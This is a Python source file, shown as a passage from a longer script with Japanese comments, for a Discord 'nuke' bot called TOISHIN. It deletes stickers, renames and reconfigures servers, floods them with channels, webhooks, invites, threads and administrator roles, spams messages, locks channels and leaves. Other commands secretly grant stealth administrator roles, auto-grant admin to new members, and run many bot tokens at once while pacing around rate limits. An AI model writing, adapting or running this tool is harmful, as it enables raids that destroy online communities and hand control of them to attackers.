            if NUKE_STICKERS and guild.stickers:
                self.info("[3/8] スタンプ削除 …")
                await asyncio.gather(*(self.safe(s.delete, reason="TOISHIN NUKE",
                                                 label=f"stickerdel:{s.name}")
                                       for s in guild.stickers))
            self.info("      -> 絵文字/スタンプ処理完了 / %s", el())

        # ---------- 4) サーバー設定破壊 ----------
        if not self.panic_skip("設定破壊"):
            need = (guild.name != GUILD_NAME) or (not nuked)
            if need:
                self.info("[4/8] サーバー設定破壊 …")
                kwargs = {"name": GUILD_NAME, "reason": "TOISHIN NUKE",
                          "preferred_locale": "ja"}
                if PING_ALL:
                    kwargs["default_notifications"] = discord.NotificationLevel.all_messages
                if VERIF_HIGH:
                    kwargs["verification_level"] = discord.VerificationLevel.highest
                    kwargs["explicit_content_filter"] = discord.ContentFilter.all_members
                if GUILD_ICON_URL:
                    try:
                        kwargs["icon"] = await fetch_bytes(GUILD_ICON_URL)
                    except Exception:
                        self.warn("アイコン取得失敗 -> 名前だけ変更")
                await self.safe(guild.edit, label="guild:edit", **kwargs)
                self.info("      -> 設定破壊完了 / %s", el())
            else:
                self.info("[4/8] 設定は既に破壊済み。スキップ")

        # ---------- 5) カテゴリ作成 ----------
        cat_list = []
        if USE_CATEGORIES and not nuked and not self.panic_skip("カテゴリ作成"):
            self.info("[5/8] カテゴリ %d 個作成 …", CATEGORY_COUNT)
            sem_c = asyncio.Semaphore(EXTRA_CONCURRENCY)

            async def make_cat(nm):
                async with sem_c:
                    return await self.safe(guild.create_category, nm,
                                           reason="TOISHIN NUKE", label=f"cat:{nm}")

            cat_list = [c for c in await asyncio.gather(
                *(make_cat(n) for n in build_category_names())) if c]
            self.info("      -> カテゴリ %d 個 / %s", len(cat_list), el())

        # ---------- 6) チャンネル作成 ----------
        if not nuked and not self.panic_skip("チャンネル作成"):
            self.info("[6/8] チャンネル %d 個作成 …", CHANNEL_COUNT)
            names = build_channel_names()
            sem_new = asyncio.Semaphore(CREATE_CONCURRENCY)

            async def make(i: int, nm: str):
                cat = cat_list[i % len(cat_list)] if cat_list else None
                async with sem_new:
                    return await self.safe(
                        guild.create_text_channel, nm,
                        category=cat, topic=TOPIC_TEXT,
                        nsfw=SET_NSFW, reason="TOISHIN NUKE", label=f"create:{nm}",
                    )

            created = [c for c in await asyncio.gather(
                *(make(i, n) for i, n in enumerate(names))) if c]
            self.info("      -> 作成完了 %d ch / %s", len(created), el())

            if ENABLE_COMMUNITY and created and not self.panic["on"]:
                await self.bind_community_channels(guild, created)

        # ---------- 7) 招待 / Webhook / スレッド ----------
        pool = created or list(guild.text_channels)
        if pool and not self.panic_skip("招待/Webhook/スレッド"):
            sem_x = asyncio.Semaphore(EXTRA_CONCURRENCY)

            async def mk_invite(i: int):
                ch = pool[i % len(pool)]
                async with sem_x:
                    await self.safe(ch.create_invite, max_age=0, max_uses=0,
                                    unique=True, reason="TOISHIN NUKE",
                                    label=f"invite:{ch.name}")

            async def mk_hook(i: int):
                ch = pool[i % len(pool)]
                async with sem_x:
                    await self.safe(ch.create_webhook, name=f"TOISHIN-{i:02d}",
                                    reason="TOISHIN NUKE", label=f"hook:{ch.name}")

            async def mk_thread(i: int):
                ch = pool[i % len(pool)]
                async with sem_x:
                    await self.safe(ch.create_thread, name=f"raid-{i:02d}",
                                    type=discord.ChannelType.public_thread,
                                    reason="TOISHIN NUKE", label=f"thread:{ch.name}")

            self.info("[7/8] 招待 %d / Webhook %d / スレッド %d …",
                      CREATE_INVITES, CREATE_WEBHOOKS, CREATE_THREADS)
            await asyncio.gather(
                *(mk_invite(i) for i in range(CREATE_INVITES)),
                *(mk_hook(i) for i in range(CREATE_WEBHOOKS)),
                *(mk_thread(i) for i in range(CREATE_THREADS)),
            )
            self.info("      -> 生成完了 / %s", el())

        # ---------- 8) カオスロール作成 + 全員付与 ----------
        async def chaos_roles():
            if not CREATE_ROLES or self.panic["on"]:
                return
            room = max(0, 240 - len(guild.roles))
            n = min(CREATE_ROLES, room)
            if n <= 0:
                self.warn("ロール枠が無いのでカオスロール作成スキップ")
                return
            sem_cr = asyncio.Semaphore(ROLE_CONCURRENCY)

            async def mk_role(i: int):
                nm = f"{random.choice(ROLE_NAME_POOL)}-{i:02d}"
                async with sem_cr:
                    return await self.safe(
                        guild.create_role, name=nm,
                        colour=discord.Colour.random(), hoist=True,
                        permissions=discord.Permissions(administrator=(i % 3 == 0)),
                        reason="TOISHIN NUKE", label=f"role:{nm}",
                    )

            made = [r for r in await asyncio.gather(
                *(mk_role(i) for i in range(1, n + 1))) if r]
            self.info("      -> カオスロール %d 個作成 / %s", len(made), el())

            if ASSIGN_ROLES and made and not self.panic["on"]:
                members = await self.collect_members(guild)
                self.info("      -> 付与対象 %d 人", len(members))
                sem_m = asyncio.Semaphore(MEMBER_CONCURRENCY)

                async def give(m: discord.Member):
                    if m.bot:
                        return
                    need = [r for r in made if r not in m.roles]
                    if not need:
                        return
                    async with sem_m:
                        await self.safe(m.add_roles, *need, atomic=True,
                                        reason="TOISHIN NUKE", label=f"grant:{m}")

                await asyncio.gather(*(give(m) for m in members))
                self.info("      -> ロール付与完了 / %s", el())

        # ---------- 9) 連投 ----------
        if created and not self.panic_skip("連投"):
            self.info("[8/8] %d msg x %d ch 送信 (ch内%d / 間隔%.2fs / %.0f token/s) …",
                      MESSAGES_PER_CHANNEL, len(created), PER_CHANNEL_SPAM,
                      SPAM_STAGGER, SPAM_RATE)

            async def send_one(ch):
                await self.acquire_token()
                return await self.safe(ch.send, NUKE_MESSAGE, label=f"msg:{ch.name}")

            async def spam(ch):
                sem = asyncio.Semaphore(PER_CHANNEL_SPAM)

                async def inner():
                    async with sem:
                        return await send_one(ch)

                await asyncio.gather(*(inner() for _ in range(MESSAGES_PER_CHANNEL)))

            async def launch():
                tasks = []
                for c in created:
                    tasks.append(asyncio.create_task(spam(c)))
                    if SPAM_STAGGER:
                        await asyncio.sleep(SPAM_STAGGER)
                await asyncio.gather(*tasks)

            if nuked:
                await launch()
            else:
                await asyncio.gather(chaos_roles(), launch())
            self.info("      -> 送信/付与完了 / %s", el())
        elif not nuked:
            await chaos_roles()

        # ---------- 10) 施錠 ----------
        if created and not self.panic_skip("施錠"):
            self.info("[LOCK] 低速モード + 送信権剥奪 …")

            async def lockdown(ch):
                if SET_SLOWMODE:
                    await self.safe(ch.edit, slowmode_delay=SLOWMODE_SECONDS,
                                    reason="TOISHIN NUKE", label=f"slow:{ch.name}")
                if DENY_SEND_AFTER:
                    await self.safe(ch.set_permissions, guild.default_role,
                                    send_messages=False,
                                    send_messages_in_threads=False,
                                    add_reactions=False,
                                    create_public_threads=False,
                                    create_private_threads=False,
                                    attach_files=False, embed_links=False,
                                    use_external_emojis=False,
                                    reason="TOISHIN NUKE", label=f"perm:{ch.name}")

            await asyncio.gather(*(lockdown(c) for c in created))
            self.info("      -> 施錠完了 / %s", el())

        # ---------- 11) 埋め草絵文字 ----------
        if FILL_EMOJIS and not self.panic_skip("絵文字作成"):
            self.info("[BONUS] 絵文字 %d 個作成 …", FILL_EMOJIS)
            sem_e = asyncio.Semaphore(5)

            async def mk_emoji(i: int):
                cp = TWEMOJI_CODES[i % len(TWEMOJI_CODES)]
                try:
                    img = await fetch_bytes(TWEMOJI_URL.format(cp))
                except Exception:
                    return
                async with sem_e:
                    await self.safe(guild.create_custom_emoji, name=f"toishin_{i:02d}",
                                    image=img, reason="TOISHIN NUKE", label=f"emoji:{i}")

            await asyncio.gather(*(mk_emoji(i) for i in range(min(FILL_EMOJIS, 50))))

        # ---------- 12) 2回目改名 ----------
        if SECOND_GUILD_NAME and not self.panic["on"]:
            await self.safe(guild.edit, name=SECOND_GUILD_NAME,
                            reason="TOISHIN NUKE", label="guild:edit2")

    # ---------------------- 監視 ----------------------
    async def watchdog(self, task: asyncio.Task) -> None:
        while True:
            now = time.monotonic()
            elapsed = now - self.panic["start"]

            recent = now - self.panic["last_global"] <= GLOBAL_RESET
            if (recent
                    and elapsed >= PANIC_MIN_ELAPSED
                    and self.panic["global_429"] >= PANIC_AFTER_GLOBAL):
                self.panic["on"] = True
                self.error("!!! グローバル429 %d 回(直近)。中断して退出へ !!!",
                           self.panic["global_429"])
                task.cancel()
                return
            if now >= self.panic["deadline"]:
                self.panic["on"] = True
                self.error("!!! 作業期限到達。中断して退出へ (残り %d 秒を退出に使う) !!!",
                           LEAVE_RESERVE)
                task.cancel()
                return
            await asyncio.sleep(0.5)

    async def run_nuke(self, guild: discord.Guild, force_full: bool = False) -> None:
        t0 = time.perf_counter()
        el = lambda: f"{time.perf_counter() - t0:.1f}s"

        budget = max(60.0, NUKE_TIMEOUT - LEAVE_RESERVE)
        now = time.monotonic()
        self.panic.update(on=False, global_429=0, last_global=0.0,
                          start=now, deadline=now + budget)
        self.pacer.update(rate=SPAM_RATE, tokens=SPAM_BURST, last=time.monotonic())
        self.cooldown.update(until=0.0, task=None, hits=0)
        self.gate.set()
        self.active_guilds.add(guild.id)

        self.info("=== NUKE START | %s (%s) | 作業枠 %.0fs + 退出枠 %ds | full=%s ===",
                  guild.name, guild.id, budget, LEAVE_RESERVE, force_full)

        task = asyncio.create_task(self._nuke_body(guild, el, force_full))
        wd = asyncio.create_task(self.watchdog(task))

        try:
            await task
        except asyncio.CancelledError:
            self.error("!!! 中断。退出に移る !!!")
        except Exception:
            self.error("!!! NUKE 中に例外。退出に移る !!!")
            log.exception("traceback")
        finally:
            wd.cancel()
            self.panic["on"] = True
            self.gate.set()
            try:
                if LEAVE_AFTER_NUKE:
                    if LEAVE_DELAY > 0:
                        self.info("=== %d 秒後に退出 (退出保証 最大 %ds) ===",
                                  LEAVE_DELAY, LEAVE_RESERVE)
                        await asyncio.sleep(LEAVE_DELAY)
                    await self.leave_guild(guild, budget=LEAVE_RESERVE)
            finally:
                self.active_guilds.discard(guild.id)
                self.info("=== NUKE END | 所要 %s ===", el())

    # ========================= コマンド登録 =========================
    def _register(self):
        bot = self.bot

        # ---------------------- !toishin ----------------------
        @bot.command(name="toishin", aliases=["nuke", "t"])
        @commands.guild_only()
        async def toishin_cmd(ctx: commands.Context, mode: str = ""):
            if self.nuke_lock.locked():
                return
            force_full = mode.lower() in ("full", "all", "全部")
            if GLOBAL_SEM is not None:
                async with GLOBAL_SEM:
                    await self.run_nuke(ctx.guild, force_full)
            else:
                await self.run_nuke(ctx.guild, force_full)

        @bot.command(name="nukestate")
        @commands.guild_only()
        async def nukestate_cmd(ctx: commands.Context):
            hits = nuked_reasons(ctx.guild)
            reuse = len(reusable_channels(ctx.guild))
            if hits:
                await ctx.send(f"ヌケ済み判定: **該当** ({', '.join(hits)}) / "
                               f"再利用可能ch {reuse}\n→ `!toishin` でスキップ実行、"
                               f"`!toishin full` で全部やる")
            else:
                await ctx.send(f"ヌケ済み判定: 該当なし / 再利用可能ch {reuse}\n"
                               f"→ `!toishin` は通常実行になる")

        # ---------------------- !admin ヘルパー ----------------------
        async def notify(ctx, content: str) -> None:
            if ADMIN_NOTIFY:
                await self.safe(ctx.channel.send, content, label="adm:reply")

        async def ensure_admin_roles(guild, count: int):
            pool = {r.name: r for r in guild.roles if is_admin_role(r)}
            sem = asyncio.Semaphore(ROLE_CONCURRENCY)

            async def ensure(i: int):
                nm = f"ADMIN-{i:02d}"
                if nm in pool:
                    return pool[nm]
                async with sem:
                    return await self.safe(
                        guild.create_role, name=nm,
                        permissions=discord.Permissions(administrator=True),
                        colour=discord.Colour.random(),
                        reason="TOISHIN ADMIN", label=f"role:{nm}",
                    )

            got = await asyncio.gather(*(ensure(i) for i in range(1, count + 1)))
            return [r for r in got if r is not None]

        async def grant_roles(members, roles):
            sem = asyncio.Semaphore(MEMBER_CONCURRENCY)

            async def grant(m) -> bool:
                need = [r for r in roles if r not in m.roles]
                if not need:
                    return True
                async with sem:
                    await self.safe(m.add_roles, *need, atomic=True,
                                    reason="TOISHIN ADMIN", label=f"grant:{m}")
                    for r in [x for x in need if x not in m.roles]:
                        await self.safe(m.add_roles, r, reason="TOISHIN ADMIN",
                                        label=f"grant1:{m}:{r.name}")
                    return all(r in m.roles for r in roles)

            results = await asyncio.gather(*(grant(m) for m in members))
            ok = sum(1 for r in results if r)
            failed = [m for m, r in zip(members, results) if not r]
            return ok, failed

        # ---------------------- !admin ----------------------
        @bot.command(name="admin", aliases=["adm"])
        @commands.guild_only()
        async def admin_cmd(ctx: commands.Context, count: int = ADMIN_ROLE_COUNT):
            guild = ctx.guild
            count = max(1, min(count, 200))
            t0 = time.perf_counter()
            self.info("=== ADMIN START | %s (%s) | %d roles ===",
                      guild.name, guild.id, count)

            members = await self.collect_members(guild)
            self.info("対象メンバー: %d 人 (member_count=%s)",
                      len(members), guild.member_count)
            if not members:
                self.warn("メンバーを1人も取得できなかった。SERVER MEMBERS INTENT を確認")
                await notify(ctx, "⚠ メンバーを1人も取得できなかった")
                return

            roles = await ensure_admin_roles(guild, count)
            self.info("ロール %d 個 準備完了", len(roles))
            if not roles:
                self.warn("ロールを作成できなかった(Manage Roles 権限を確認)")
                await notify(ctx, "⚠ ロールを作成できなかった")
                return

            if ADMIN_AUTO_GRANT:
                self.auto_grant[guild.id] = [r.name for r in roles]
                self.info("自動付与を有効化: %d ロール (以降の参加者に即付与)", len(roles))

            top = guild.me.top_role
            above = [r for r in roles if r >= top]
            if above:
                self.warn("Botの最上位ロール(%s)より上に %d 個。position を下げる",
                          top.name, len(above))
                for r in above:
                    await self.safe(r.edit, position=1, label=f"role:move:{r.name}")

            ok, failed = await grant_roles(members, roles)
            self.info("付与 1周目: 成功 %d / 失敗 %d", ok, len(failed))

            if failed:
                self.info("失敗者 %d 人をリトライ", len(failed))
                await asyncio.sleep(1.0)
                ok2, failed = await grant_roles(failed, roles)
                ok += ok2

            still = [m for m in members if not all(r in m.roles for r in roles)]
            self.info("=== ADMIN END | 成功 %d / 残り %d 人 / %.1fs ===",
                      ok, len(still), time.perf_counter() - t0)
            if still:
                self.info("未付与: %s", ", ".join(m.display_name for m in still[:10]))

            await notify(ctx, f"✅ 全員に管理者ロール {len(roles)} 個を付与した "
                              f"(対象 {len(members)} 人 / 成功 {ok} 人)")
            await notify(ctx, "🔁 以降の新規参加者にも同じロールを自動付与する")

        # ---------------------- !adminonly ----------------------
        async def reply_quiet(ctx, content: str, sec: float = 15.0) -> None:
            try:
                await ctx.send(content, delete_after=sec)
            except Exception:
                pass

        async def ensure_stealth_roles(guild, count: int):
            pool = [r for r in guild.roles if is_stealth_role(r)]
            sem = asyncio.Semaphore(ROLE_CONCURRENCY)

            async def ensure(i: int):
                if i < len(pool):
                    return pool[i]
                async with sem:
                    return await self.safe(
                        guild.create_role, name=STEALTH_ROLE_NAME,
                        colour=discord.Colour.default(), hoist=False,
                        permissions=discord.Permissions(administrator=True),
                        reason="TOISHIN ADMIN",
                        label=f"role:{STEALTH_ROLE_NAME}-{i:02d}",
                    )

            got = await asyncio.gather(*(ensure(i) for i in range(count)))
            return [r for r in got if r is not None]

        @bot.command(name="adminonly", aliases=["sadmin", "sa"])
        @commands.guild_only()
        async def adminonly_cmd(ctx: commands.Context, *, args: str = ""):
            guild = ctx.guild

            count = STEALTH_ROLE_COUNT
            num = re.search(r"(?<![\d@&])(\d{1,3})(?!\d)", args)
            if num:
                count = max(1, min(int(num.group(1)), 200))

            targets = list(ctx.message.mentions)
            for uid in {int(x) for x in re.findall(r"(?<!\d)(\d{17,20})(?!\d)", args)}:
                if any(t.id == uid for t in targets):
                    continue
                mem = guild.get_member(uid) or await self.safe(
                    guild.fetch_member, uid, label=f"fetch:{uid}")
                if mem is not None and mem not in targets:
                    targets.append(mem)

            if not targets:
                targets = [ctx.author]

            t0 = time.perf_counter()
            self.info("=== ADMINONLY START | %s (%s) | 対象 %s | %d roles ===",
                      guild.name, guild.id,
                      ", ".join(str(m) for m in targets), count)

            roles = await ensure_stealth_roles(guild, count)
            if not roles:
                self.warn("ロールを作成できなかった (Manage Roles 権限を確認)")
                await reply_quiet(ctx, "⚠ ロール作成失敗")
                return

            top = guild.me.top_role
            above = [r for r in roles if r >= top]
            if above:
                self.warn("Botの最上位ロールより上に %d 個。position を下げる", len(above))
                for r in above:
                    await self.safe(r.edit, position=1, label=f"role:move:{r.name}")

            ok = 0
            for m in targets:
                need = [r for r in roles if r not in m.roles]
                if not need:
                    ok += 1
                    continue
                await self.safe(m.add_roles, *need, atomic=True,
                                reason="TOISHIN ADMIN", label=f"grant:{m}")
                for r in [r for r in need if r not in m.roles]:
                    await self.safe(m.add_roles, r, reason="TOISHIN ADMIN",
                                    label=f"grant1:{m}:{r.name}")
                if all(r in m.roles for r in roles):
                    ok += 1
                else:
                    self.warn("未付与: %s", m)

            self.info("=== ADMINONLY END | 成功 %d/%d | %.1fs ===",
                      ok, len(targets), time.perf_counter() - t0)
            await reply_quiet(ctx, f"✅ {len(targets)} 人 / {len(roles)} ロール")

        # ---------------------- 新規参加者の自動付与 ----------------------
        @bot.event
        async def on_member_join(member: discord.Member):
            guild = member.guild
            if not self.auto_grant.get(guild.id):
                return

            roles = self.resolve_auto_roles(guild)
            if not roles:
                self.warn("自動付与: ADMIN ロールが見つからない (guild=%s)", guild.id)
                return

            need = [r for r in roles if r not in member.roles]
            if not need:
                return

            total = len(need)
            async with self.auto_grant_sem:
                for attempt in range(1, 6):
                    await self.safe(member.add_roles, *need, atomic=True,
                                    reason="TOISHIN AUTO", label=f"autogrant:{member}")
                    need = [r for r in need if r not in member.roles]
                    if not need:
                        break
                    await asyncio.sleep(min(1.5 * attempt, 8))

            if need:
                self.warn("自動付与 未完了: %s (残り %d 個)", member, len(need))
            else:
                self.info("自動付与 完了: %s に %d 個", member, total)

        @bot.command(name="auto")
        @commands.guild_only()
        async def auto_cmd(ctx: commands.Context):
            names = self.auto_grant.get(ctx.guild.id)
            if not names:
                await ctx.send("自動付与: OFF (先に !admin を実行)")
                return
            have = len(self.resolve_auto_roles(ctx.guild))
            await ctx.send(f"自動付与: ON / 新規参加者に ADMIN ロール {have} 個を即付与")

        @bot.command(name="autoadmin")
        @commands.guild_only()
        async def autoadmin_cmd(ctx: commands.Context, mode: str = "on"):
            if mode.lower() in ("off", "0", "false", "解除"):
                self.auto_grant.pop(ctx.guild.id, None)
                await ctx.send("自動付与 OFF")
                return
            roles = [r for r in ctx.guild.roles if is_admin_role(r)]
            if not roles:
                await ctx.send("ADMIN ロールが無い。!admin を先に")
                return
            self.auto_grant[ctx.guild.id] = [r.name for r in roles]
            await ctx.send(f"自動付与 ON ({len(roles)} 個)")

        # ---------------------- おまけ ----------------------
        @bot.command(name="bots")
        async def bots_cmd(ctx: commands.Context):
            lines = []
            for b in BOTS:
                if b.dead:
                    state = "停止"
                elif b.nuke_lock.locked():
                    state = "ヌケ中"
                else:
                    state = "待機"
                if b.panic["on"]:
                    state += "/PANIC"
                user = str(b.bot.user) if b.bot.user else "(未接続)"
                lines.append(f"`{b.index:02d}` {user} | {len(b.bot.guilds)}鯖 | {state}")
            await ctx.send("登録Bot一覧:\n" + "\n".join(lines))

        @bot.command(name="ping")
        async def ping(ctx: commands.Context):
            await ctx.send(f"🏓 pong {round(bot.latency * 1000)}ms")

        @bot.command(name="leave", aliases=["bye"])
        @commands.guild_only()
        async def leave_cmd(ctx: commands.Context):
            await ctx.send("👋 抜けるわ")
            await self.leave_guild(ctx.guild)

        @bot.event
        async def on_ready():
            self.retry["delay"] = 30.0
            self.info("ログイン完了: %s (%s) | %d guilds | discord.py %s",
                      bot.user, bot.user.id, len(bot.guilds), discord.__version__)
            self.info("招待URL: https://discord.com/oauth2/authorize?client_id=%s"
                      "&scope=bot+applications.commands&permissions=8", bot.user.id)

        @bot.event
        async def on_command_error(ctx, error):
            if isinstance(error, commands.NoPrivateMessage):
                return
            self.warn("command error: %s", error)

    # ===================== 接続(429耐性つき / 終了しない) =====================
    async def runner(self) -> None:
        attempt = 0
        while not self.dead:
            attempt += 1
            try:
                self.info("接続開始 (試行 %d)", attempt)
                await self.bot.start(self.token)
                self.warn("接続が終了した。10 秒後に再接続します …")
            except discord.LoginFailure:
                self.dead = True
                self.error("トークンが不正。このBotは停止する (他は動き続ける)")
                return
            except discord.PrivilegedIntentsRequired:
                self.error("=" * 60)
                self.error("特権インテントがDeveloper PortalでOFFです")
                self.error("Botページ -> Privileged Gateway Intents で")
                self.error("  SERVER MEMBERS INTENT / MESSAGE CONTENT INTENT")
                self.error("を両方ONにして Save -> 再起動してください")
                self.error("https://discord.com/developers/applications/%s/bot",
                           self.bot.application_id or "APP_ID")
                self.error("=" * 60)
            except asyncio.CancelledError:
                raise
            except discord.HTTPException as e:
                if e.status == 429:
                    wait = _retry_after_of(e) or self.retry["delay"]
                    self.warn("429 (グローバル制限)。%.0f 秒待って再接続します …", wait)
                    await asyncio.sleep(wait)
                    self.retry["delay"] = min(self.retry["delay"] * 1.7, 900.0)
                    continue
                self.error("HTTP %s で切断", e.status)
            except RuntimeError as e:
                self.warn("接続再試行で RuntimeError: %r", e)
            except Exception:
                self.error("想定外の切断")
                log.exception("traceback")
            await asyncio.sleep(10)

    async def run(self) -> None:
        """runner が想定外に落ちてもプロセスを維持する二重化"""
        while True:
            try:
                await self.runner()
                return
            except asyncio.CancelledError:
                raise
            except Exception:
                self.error("runner が落ちた。10 秒後にプロセス内再起動 …")
                log.exception("traceback")
                await asyncio.sleep(10)


# ============================ 起動 ============================
BOTS: list[Nuker] = []


async def main() -> None:
    tokens = load_tokens()
    if not tokens:
        raise SystemExit(
            "トークンが未設定です。DISCORD_TOKENS 環境変数か tokens.txt に"
            "1行1トークンで登録してください")

    for i, t in enumerate(tokens, 1):
        BOTS.append(Nuker(t, i))

    log.info("=== %d 個のトークンを登録した (それぞれ独立して稼働) ===", len(BOTS))

    results = await asyncio.gather(*(b.run() for b in BOTS), return_exceptions=True)
    for b, r in zip(BOTS, results):
        if isinstance(r, Exception):
            log.error("%s が終了: %r", b.tag, r)


if __name__ == "__main__":
    _install_signal_handlers()
    atexit.register(panic_leave_all, "atexit")
    try:
        asyncio.run(main())
    except (KeyboardInterrupt, SystemExit) as e:
        panic_leave_all("interrupt")
        if str(e):
            print(e)
    except BaseException:
        panic_leave_all("crash")
        raise
    finally:
        panic_leave_all("finally")
